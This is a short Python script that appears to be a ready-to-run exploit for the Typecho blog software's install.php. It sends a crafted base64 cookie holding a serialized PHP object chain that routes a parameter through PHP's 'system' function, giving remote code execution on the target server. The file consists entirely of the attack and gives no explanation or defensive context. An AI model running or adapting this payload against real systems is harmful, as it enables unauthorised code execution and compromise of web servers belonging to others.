import requests
url = "http://victim/install.php?finish=1"
cookies = {"__typecho_config": "YToyOntzOjc6ImFkYXB0ZXIiO086MTI6IlR5cGVjaG9fRmVlZCI6NDp7czoxOToiAFR5cGVjaG9fRmVlZABfaXRlbXMiO2E6MTp7aTowO2E6MTp7czo2OiJhdXRob3IiO086MTU6IlR5cGVjaG9fUmVxdWVzdCI6Mjp7czoyNDoiAFR5cGVjaG9fUmVxdWVzdABfcGFyYW1zIjthOjE6e3M6MTA6InNjcmVlbk5hbWUiO3M6OToicGhwaW5mbygpIjt9czoyNDoiAFR5cGVjaG9fUmVxdWVzdABfZmlsdGVyIjthOjE6e2k6MDtzOjY6InN5c3RlbSI7fX19fX1zOjY6InByZWZpeCI7czo3OiJ0eXBlY2hvIjt9"}
headers = {"Referer": "http://victim/install.php"}
r = requests.get(url, cookies=cookies, headers=headers)
print(r.text)
